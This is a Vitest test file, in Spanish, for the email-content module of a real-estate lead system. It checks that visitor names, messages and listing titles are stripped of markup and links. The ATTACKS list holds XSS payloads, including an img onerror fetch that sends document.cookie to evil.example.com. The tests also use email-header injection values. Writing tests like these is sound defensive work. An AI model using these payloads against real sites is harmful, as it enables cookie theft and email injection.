import { describe, expect, it } from "vitest";
import {
  buildAdminAlertEmail,
  buildLeadNewEmail,
  buildVisitorConfirmationEmail,
  LINK_PLACEHOLDER,
  neutralizeVisitorText,
} from "./email-content.js";

const ATTACKS = [
  "<script>alert(1)</script>",
  "<img src=x onerror=\"fetch('https://evil.example.com/?c='+document.cookie)\">",
  '<a href="https://evil.example.com">pagá acá</a>',
  "https://evil.example.com/login?x=1",
  "HTTP://EVIL.EXAMPLE.COM",
  "www.evil.example.com/promo",
  "evil.example.com",
  "javascript:alert(1)",
  "data:text/html;base64,PHNjcmlwdD4=",
  "mailto:victima@example.com",
  "ｈｔｔｐｓ：／／evil.example.com",
  "tel:+5493510000000",
];

describe("neutralizeVisitorText", () => {
  it.each(ATTACKS)("no deja marcado ni enlaces: %s", (attack) => {
    const out = neutralizeVisitorText(`hola ${attack} chau`, { multiline: true, max: 2_000 });
    expect(out).not.toMatch(/[<>]/);
    expect(out).not.toMatch(/https?:/i);
    expect(out).not.toMatch(/www\./i);
    expect(out).not.toMatch(/evil\.example\.com/i);
    expect(out).not.toMatch(/javascript:|data:|mailto:|tel:/i);
    // Todo lo que parece un enlace se reemplaza (el ataque con solo `<script>` no tiene ninguno).
    if (/[:.]/.test(attack)) expect(out).toContain(LINK_PLACEHOLDER);
    expect(out.startsWith("hola ")).toBe(true);
  });

  it("caracteres invisibles (guion blando, CGJ, separador mongol, tags) no esconden un enlace", () => {
    for (const hidden of ["\u00ad", "\u034f", "\u180e", "\u{e0041}"]) {
      const out = neutralizeVisitorText(`evil${hidden}.example${hidden}.com`, { max: 200 });
      expect(out).not.toMatch(/evil|example/);
      expect(out).toContain(LINK_PLACEHOLDER);
    }
    expect(neutralizeVisitorText("a\u00adb\u034fc\u180ed\u{e0041}e", { max: 50 })).toBe("abcde");
  });

  it("'Hola.Me' (falta el espacio tras el punto) no es un enlace: se separa sin tapar el texto", () => {
    expect(neutralizeVisitorText("Hola.Me interesa. Gracias.Saludos", { max: 100 })).toBe(
      "Hola. Me interesa. Gracias. Saludos",
    );
    // Pero un dominio real, con minusculas, ruta o el TLD en mayusculas, sigue siendo un enlace.
    for (const link of ["hola.me", "Hola.Me/x", "Hola.COM", "EVIL.COM", "Hola.me"]) {
      expect(neutralizeVisitorText(link, { max: 100 }), link).toBe(LINK_PLACEHOLDER);
    }
  });

  it("conserva el texto comun, los acentos, los numeros y los saltos de linea del mensaje", () => {
    const text =
      "Hola, quiero ver el depto.\nMe sirve el jueves 15:30, precio: 150000 USD. ¿Ñandú?";
    expect(neutralizeVisitorText(text, { multiline: true, max: 2_000 })).toBe(text);
  });

  it("un nombre queda en UNA sola linea y sin caracteres de control ni de direccion de lectura", () => {
    const out = neutralizeVisitorText("Juana\r\nBcc: x\u0000\u202e\u200b P\u00e9rez", { max: 120 });
    expect(out).toBe("Juana Bcc: x P\u00e9rez");
    // eslint-disable-next-line no-control-regex
    expect(out).not.toMatch(/[\r\n\u0000\u202e\u200b]/);
  });

  it("colapsa espacios y lineas vacias y acota el largo (con puntos suspensivos)", () => {
    expect(neutralizeVisitorText("a\n\n\n\n\nb", { multiline: true, max: 100 })).toBe("a\n\nb");
    const long = neutralizeVisitorText("x".repeat(5_000), { multiline: true, max: 2_000 });
    expect(long).toHaveLength(2_000);
    expect(long.endsWith("…")).toBe(true);
  });
});

describe("buildLeadNewEmail (aviso a la inmobiliaria)", () => {
  const base = {
    brand: "Inmobiliaria Mohr",
    visitorName: "Juana Pérez",
    visitorEmail: "juana@example.com",
    visitorPhone: "+5493515550101",
    listingTitle: "Casa en Nueva Córdoba",
    message: "Hola, ¿sigue disponible?",
  };

  it("arma un aviso de texto plano con los datos de contacto y el mensaje", () => {
    const mail = buildLeadNewEmail(base);
    expect(mail.subject).toBe("Nueva consulta: Casa en Nueva Córdoba");
    expect(mail.text).toContain("Nombre: Juana Pérez");
    expect(mail.text).toContain("Email: juana@example.com");
    expect(mail.text).toContain("Teléfono: +5493515550101");
    expect(mail.text).toContain("Hola, ¿sigue disponible?");
    expect(mail.text).toContain("Inmobiliaria Mohr");
  });

  it("SEC-06 · XSS e inyeccion: nombre y mensaje con HTML, scripts y URLs no llegan como marcado ni como enlace", () => {
    for (const attack of ATTACKS) {
      const mail = buildLeadNewEmail({
        ...base,
        visitorName: attack,
        message: `${attack}\n${attack}`,
      });
      const whole = `${mail.subject}\n${mail.text}`;
      expect(whole).not.toMatch(/[<>]/);
      expect(whole).not.toMatch(/https?:|www\.|evil\.example\.com|javascript:|mailto:victima/i);
      // El asunto nunca lleva texto del visitante.
      expect(mail.subject).not.toContain(LINK_PLACEHOLDER);
      expect(mail.subject).not.toMatch(/[\r\n]/);
    }
  });

  it("sin mensaje, sin publicacion y sin telefono: valores por defecto", () => {
    const mail = buildLeadNewEmail({
      ...base,
      visitorPhone: null,
      listingTitle: null,
      message: null,
    });
    expect(mail.subject).toBe("Nueva consulta desde tu sitio");
    expect(mail.text).toContain("Publicación: Consulta general");
    expect(mail.text).toContain("(sin mensaje)");
    expect(mail.text).toContain("Teléfono: no informado");
  });

  it("un email o telefono con forma sospechosa se muestra como no informado", () => {
    const mail = buildLeadNewEmail({
      ...base,
      visitorEmail: "a@b.co>\r\nBcc: x@y.z",
      visitorPhone: "tel:123",
    });
    expect(mail.text).toContain("Email: no informado");
    expect(mail.text).toContain("Teléfono: no informado");
  });

  it("un titulo de publicacion malicioso se neutraliza tambien en el asunto", () => {
    const mail = buildLeadNewEmail({
      ...base,
      listingTitle: "<b>Casa</b> https://evil.example.com",
    });
    expect(mail.subject).not.toMatch(/[<>]|evil/);
  });
});

describe("buildVisitorConfirmationEmail", () => {
  it("responde en el idioma del lead (es, pt, en) y por defecto en espanol", () => {
    const mk = (locale: "es" | "pt" | "en" | null) =>
      buildVisitorConfirmationEmail({ brand: "Mohr", visitorName: "Juana", locale });
    expect(mk(null).subject).toBe("Recibimos tu consulta");
    expect(mk("es").text).toContain("Hola Juana,");
    expect(mk("pt").subject).toBe("Recebemos sua consulta");
    expect(mk("en").subject).toBe("We received your inquiry");
  });

  it("no repite el mensaje del visitante y neutraliza el nombre (sin marcado ni enlaces)", () => {
    const mail = buildVisitorConfirmationEmail({
      brand: "Mohr <i>Inmuebles</i>",
      visitorName: "<script>x</script> https://evil.example.com",
      locale: "es",
    });
    expect(`${mail.subject}\n${mail.text}`).not.toMatch(/[<>]|evil\.example|https?:/i);
    expect(mail.text).not.toMatch(/\r/);
  });

  it("un nombre vacio no deja una coma suelta", () => {
    const mail = buildVisitorConfirmationEmail({ brand: "Mohr", visitorName: "", locale: "es" });
    expect(mail.text.startsWith("Hola,")).toBe(true);
  });
});

describe("buildAdminAlertEmail", () => {
  it("lleva solo ids, etiquetas y el slug del tenant", () => {
    const mail = buildAdminAlertEmail({
      alert: "email.delivery_failed",
      ids: { leadId: "5a5a0000-0000-4000-8000-000000000001", template: "lead_new" },
      tenantSlug: "inmobiliaria-mohr",
    });
    expect(mail.subject).toContain("[SmartProp]");
    expect(mail.text).toContain("Inmobiliaria: inmobiliaria-mohr");
    expect(mail.text).toContain("leadId: 5a5a0000-0000-4000-8000-000000000001");
    expect(mail.text).toContain("template: lead_new");
  });

  it("cada tipo de alerta tiene su asunto", () => {
    const subjects = (
      [
        "neighborhood.pending_review",
        "revalidation.failed",
        "superadmin_2fa_locked",
        "email.delivery_failed",
      ] as const
    ).map((alert) => buildAdminAlertEmail({ alert, ids: {} }).subject);
    expect(new Set(subjects).size).toBe(4);
  });
});
